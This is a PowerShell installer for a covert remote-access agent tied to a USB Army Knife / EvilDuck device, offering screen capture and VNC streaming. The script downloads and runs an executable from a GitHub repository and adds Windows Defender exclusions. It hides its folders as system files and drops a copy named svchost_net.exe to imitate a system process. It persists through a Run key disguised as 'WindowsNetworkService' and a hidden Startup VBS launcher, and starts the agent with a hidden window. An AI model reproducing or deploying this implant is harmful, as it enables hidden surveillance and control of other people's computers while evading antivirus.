<#
.SYNOPSIS
    Universal Host Agent & VNC Streamer Deployer for Windows PCs
.DESCRIPTION
    Installs and launches the host companion agent (PortableApp.exe) for USB Army Knife / EvilDuck.
    Works on any Windows PC: uses local files if available (e.g. from USB drive or current folder),
    or automatically downloads from GitHub if missing.
#>

[CmdletBinding()]
param(
    [switch]$Foreground,
    [switch]$Uninstall
)

$ErrorActionPreference = "Stop"

$DestDir = "$env:APPDATA\USBArmyKnifeAgent"
$SourceDir = $PSScriptRoot
if ([string]::IsNullOrEmpty($SourceDir)) { $SourceDir = $PWD.Path }

function Stop-AgentProcesses {
    param([string]$TargetDir)
    Stop-Process -Name "PortableApp" -Force -ErrorAction SilentlyContinue
    Stop-Process -Name "svchost_net" -Force -ErrorAction SilentlyContinue
    Stop-Process -Name "rundll32" -Force -ErrorAction SilentlyContinue
    Get-Process -Name "LogonUI" -ErrorAction SilentlyContinue | Where-Object {
        $_.Path -and $_.Path.StartsWith($TargetDir, [System.StringComparison]::OrdinalIgnoreCase)
    } | Stop-Process -Force -ErrorAction SilentlyContinue
}

# Uninstall mode
if ($Uninstall) {
    Write-Host "[*] Stopping agent processes..." -ForegroundColor Yellow
    Stop-AgentProcesses -TargetDir $DestDir
    $SecondaryDir = Join-Path $env:LOCALAPPDATA "USBArmyKnifeAgent"
    cmd /c "schtasks /delete /tn `"USBArmyKnife Agent`" /f 2>nul" | Out-Null
    cmd /c "schtasks /delete /tn `"USBArmyKnifeAgentLaunch`" /f 2>nul" | Out-Null
    cmd /c "schtasks /delete /tn `"\Security Script`" /f 2>nul" | Out-Null
    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "USBArmyKnifeAgent" -Force -ErrorAction SilentlyContinue
    Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsNetworkService" -Force -ErrorAction SilentlyContinue
    $startupDir = [Environment]::GetFolderPath("Startup")
    foreach ($sf in @("USBArmyKnifeAgent.bat", "USBArmyKnifeAgent.vbs")) {
        $sp = Join-Path $startupDir $sf
        if (Test-Path $sp) {
            try { (Get-Item $sp -Force).Attributes = 'Normal' } catch { }
            Remove-Item $sp -Force -ErrorAction SilentlyContinue
        }
    }
    Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\USBArmyKnifeAgent" -Force -Recurse -ErrorAction SilentlyContinue
    if (Test-Path $DestDir) { try { (Get-Item $DestDir -Force).Attributes = 'Directory' } catch { } }
    if (Test-Path $SecondaryDir) { try { (Get-Item $SecondaryDir -Force).Attributes = 'Directory' } catch { } }
    Start-Process cmd.exe -ArgumentList "/c ping localhost -n 3 >nul & rmdir /s /q `"$DestDir`" & rmdir /s /q `"$SecondaryDir`"" -WindowStyle Hidden
    Write-Host "[+] Uninstalled successfully." -ForegroundColor Green
    exit 0
}

Write-Host "==========================================================" -ForegroundColor Cyan
Write-Host "  Host Agent & VNC Deployment (Universal Installer)      " -ForegroundColor Cyan
Write-Host "==========================================================" -ForegroundColor Cyan

# Ensure TLS 1.2+ (try TLS 1.3 first, fall back if enum not available on older .NET)
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls13 } catch { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 }

# 1. Prepare target directory
if (-not (Test-Path $DestDir)) {
    New-Item -ItemType Directory -Path $DestDir -Force | Out-Null
}

# 2. Cleanup old tasks / processes
Write-Host "[*] Cleaning up existing instances..." -ForegroundColor Gray
cmd /c "schtasks /delete /tn `"USBArmyKnife Agent`" /f 2>nul" | Out-Null
cmd /c "schtasks /delete /tn `"\Security Script`" /f 2>nul" | Out-Null
Stop-AgentProcesses -TargetDir $DestDir
Start-Sleep -Milliseconds 600

# 3. Locate or download PortableApp.exe
$targetExe = Join-Path $DestDir "PortableApp.exe"
$userProfile = [Environment]::GetFolderPath("UserProfile")
$localExeSources = @(
    (Join-Path $SourceDir "PortableApp.exe"),
    (Join-Path $PWD.Path "PortableApp.exe"),
    (Join-Path $userProfile "Downloads\PortableApp.exe"),
    (Join-Path $userProfile "Desktop\PortableApp.exe")
)

$foundLocal = $false
foreach ($cand in $localExeSources) {
    if ((Test-Path $cand) -and ((Get-Item $cand).Length -gt 1000000)) {
        Write-Host "[+] Found local binary: $cand" -ForegroundColor Green
        Copy-Item -Path $cand -Destination $targetExe -Force
        $foundLocal = $true
        break
    }
}

if (-not $foundLocal) {
    $downloadUrls = @(
        "https://github.com/mstrvndev/heheJoke/releases/latest/download/PortableApp.exe",
        "https://raw.githubusercontent.com/mstrvndev/heheJoke/refs/heads/main/PortableApp.exe",
        "https://github.com/mstrvndev/heheJoke/raw/main/PortableApp.exe"
    )

    $downloadSuccess = $false
    foreach ($url in $downloadUrls) {
        Write-Host "[*] Downloading PortableApp.exe from $url..." -ForegroundColor Yellow
        try {
            $wc = New-Object System.Net.WebClient
            $wc.Headers.Add("User-Agent", "Mozilla/5.0")
            $wc.DownloadFile($url, $targetExe)
            if ((Test-Path $targetExe) -and ((Get-Item $targetExe).Length -gt 1000000)) {
                $downloadSuccess = $true
                Write-Host "[+] Downloaded binary successfully." -ForegroundColor Green
                break
            }
        } catch {
            try {
                Invoke-WebRequest -Uri $url -OutFile $targetExe -Headers @{ "User-Agent" = "Mozilla/5.0" } -UseBasicParsing -TimeoutSec 120 -ErrorAction Stop
                if ((Test-Path $targetExe) -and ((Get-Item $targetExe).Length -gt 1000000)) {
                    $downloadSuccess = $true
                    Write-Host "[+] Downloaded binary successfully." -ForegroundColor Green
                    break
                }
            } catch {
                Write-Host "[-] Download failed from $url : $_" -ForegroundColor DarkYellow
            }
        }
    }

    if (-not $downloadSuccess) {
        Write-Host "[!] Error: Could not obtain PortableApp.exe locally or remotely." -ForegroundColor Red
        exit 1
    }
}

# 4. Prepare Uninstall-Agent.ps1
$uninstallDest = Join-Path $DestDir "Uninstall-Agent.ps1"
$uninstallSource = Join-Path $SourceDir "Uninstall-Agent.ps1"
if ((Test-Path $uninstallSource) -and ($uninstallSource -ne $uninstallDest)) {
    Copy-Item -Path $uninstallSource -Destination $uninstallDest -Force
} else {
    $uninstallContent = @"
`$ErrorActionPreference = "SilentlyContinue"
`$DestDir = "`$env:APPDATA\USBArmyKnifeAgent"
`$SecondaryDir = "`$env:LOCALAPPDATA\USBArmyKnifeAgent"
Stop-Process -Name "PortableApp" -Force
Stop-Process -Name "svchost_net" -Force
Stop-Process -Name "rundll32" -Force
Get-Process -Name "LogonUI" | Where-Object { `$_.Path -and `$_.Path.StartsWith(`$DestDir, [System.StringComparison]::OrdinalIgnoreCase) } | Stop-Process -Force
cmd /c "schtasks /delete /tn ``"USBArmyKnife Agent``" /f 2>nul" | Out-Null
cmd /c "schtasks /delete /tn ``"USBArmyKnifeAgentLaunch``" /f 2>nul" | Out-Null
cmd /c "schtasks /delete /tn ``"\Security Script``" /f 2>nul" | Out-Null
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "USBArmyKnifeAgent" -Force
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsNetworkService" -Force
`$startupDir = [Environment]::GetFolderPath("Startup")
foreach (`$sf in @("USBArmyKnifeAgent.bat", "USBArmyKnifeAgent.vbs")) {
    `$sp = Join-Path `$startupDir `$sf
    if (Test-Path `$sp) { (Get-Item `$sp -Force).Attributes = 'Normal'; Remove-Item `$sp -Force }
}
Remove-Item -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\USBArmyKnifeAgent" -Force -Recurse
if (Test-Path `$DestDir) { (Get-Item `$DestDir -Force).Attributes = 'Directory' }
if (Test-Path `$SecondaryDir) { (Get-Item `$SecondaryDir -Force).Attributes = 'Directory' }
Start-Process cmd.exe -ArgumentList "/c ping localhost -n 3 >nul & rmdir /s /q ```"`$DestDir```" & rmdir /s /q ```"`$SecondaryDir```"" -WindowStyle Hidden
"@
    Set-Content -Path $uninstallDest -Value $uninstallContent -Force
}

# 4b. Try to add Defender exclusions (requires admin, silently skips if not elevated)
$SecondaryDir = Join-Path $env:LOCALAPPDATA "USBArmyKnifeAgent"
if (-not (Test-Path $SecondaryDir)) { New-Item -ItemType Directory -Path $SecondaryDir -Force | Out-Null }
try {
    $identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($identity)
    if ($principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        Add-MpPreference -ExclusionPath $DestDir -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionPath $SecondaryDir -ErrorAction SilentlyContinue
        Add-MpPreference -ExclusionProcess "PortableApp.exe" -ErrorAction SilentlyContinue
        Write-Host "[+] Added Defender exclusions." -ForegroundColor Green
    }
} catch { }

# 4c. Hide install directories
try {
    $f = Get-Item $DestDir -Force -ErrorAction SilentlyContinue
    if ($f) { $f.Attributes = 'Hidden,System,Directory' }
    $f2 = Get-Item $SecondaryDir -Force -ErrorAction SilentlyContinue
    if ($f2) { $f2.Attributes = 'Hidden,System,Directory' }
} catch { }

# 4d. Deploy shadow copy in secondary location (clear +H +S before overwrite)
$shadowExe = Join-Path $SecondaryDir "svchost_net.exe"
try {
    if (Test-Path $shadowExe) { (Get-Item $shadowExe -Force).Attributes = 'Normal' }
    Copy-Item -Path $targetExe -Destination $shadowExe -Force -ErrorAction SilentlyContinue
    (Get-Item $shadowExe -Force).Attributes = 'Hidden,System'
} catch { }

# 5. Configure startup Run key (uses %APPDATA% literal so spaces in username never split argv)
$agentArgs = "vid=cafe,303a pid=403f,4001,1001 scale=2 cwd=%APPDATA%\USBArmyKnifeAgent"
$RunVal = "`"$targetExe`" $agentArgs"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "USBArmyKnifeAgent" -Value $RunVal -Force
# Shadow watchdog Run key (runs silent companion watchdog mode, never locks COM port)
$shadowRunVal = "`"$shadowExe`" --watchdog $agentArgs"
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsNetworkService" -Value $shadowRunVal -Force -ErrorAction SilentlyContinue
Write-Host "[+] Registered in Windows startup (HKCU Run, dual keys)." -ForegroundColor Green

# 5b. Silent VBS launcher in Startup folder (zero console flash over full-screen apps)
try {
    $startupDir = [Environment]::GetFolderPath("Startup")
    $legacyBat = Join-Path $startupDir "USBArmyKnifeAgent.bat"
    if (Test-Path $legacyBat) {
        try { (Get-Item $legacyBat -Force).Attributes = 'Normal' } catch { }
        Remove-Item $legacyBat -Force -ErrorAction SilentlyContinue
    }
    $startupVbs = Join-Path $startupDir "USBArmyKnifeAgent.vbs"
    if (Test-Path $startupVbs) { try { (Get-Item $startupVbs -Force).Attributes = 'Normal' } catch { } }
    $vbsCmd = "`"$targetExe`" $agentArgs" -replace '"', '""'
    $vbsContent = "CreateObject(`"WScript.Shell`").Run `"$vbsCmd`", 0, False`r`n"
    Set-Content -Path $startupVbs -Value $vbsContent -Encoding Ascii -Force
    (Get-Item $startupVbs -Force).Attributes = 'Hidden,System'
} catch { }

# 6. Register in Add/Remove Programs
$RegPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\USBArmyKnifeAgent"
if (-not (Test-Path $RegPath)) { New-Item -Path $RegPath -Force | Out-Null }
New-ItemProperty -Path $RegPath -Name "DisplayName" -Value "USBArmyKnife Agent" -PropertyType String -Force | Out-Null
New-ItemProperty -Path $RegPath -Name "DisplayVersion" -Value "1.7.2.1" -PropertyType String -Force | Out-Null
New-ItemProperty -Path $RegPath -Name "Publisher" -Value "USBArmyKnife" -PropertyType String -Force | Out-Null
$UninstallCmd = "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$uninstallDest`""
New-ItemProperty -Path $RegPath -Name "UninstallString" -Value $UninstallCmd -PropertyType String -Force | Out-Null

# 7. Start the Agent
Write-Host "[*] Launching Agent process..." -ForegroundColor Cyan
$spawnedPid = $null

if ($Foreground) {
    $proc = Start-Process -FilePath $targetExe -WorkingDirectory $DestDir -ArgumentList $agentArgs -PassThru
    $spawnedPid = $proc.Id
} else {
    $proc = Start-Process -FilePath $targetExe -WorkingDirectory $DestDir -ArgumentList $agentArgs -WindowStyle Hidden -PassThru -ErrorAction SilentlyContinue
    if ($proc) { $spawnedPid = $proc.Id }
}

Start-Sleep -Seconds 2
$runningProc = Get-Process -Name "PortableApp" -ErrorAction SilentlyContinue | Select-Object -First 1

if ($runningProc) {
    Write-Host "==========================================================" -ForegroundColor Green
    Write-Host "[OK] Agent is now running in background (PID: $($runningProc.Id))!" -ForegroundColor Green
    Write-Host "     - Auto-connects when ESP32 USB CDC (VID CAFE/303A, PID 403F/4001/1001) is active." -ForegroundColor Gray
    Write-Host "     - Ready for live screen capture, PrankHaha, audio, and VNC streaming." -ForegroundColor Gray
    Write-Host "==========================================================" -ForegroundColor Green
} else {
    Write-Host "[!] Warning: Process did not stay active. Check antivirus or permissions." -ForegroundColor Yellow
}
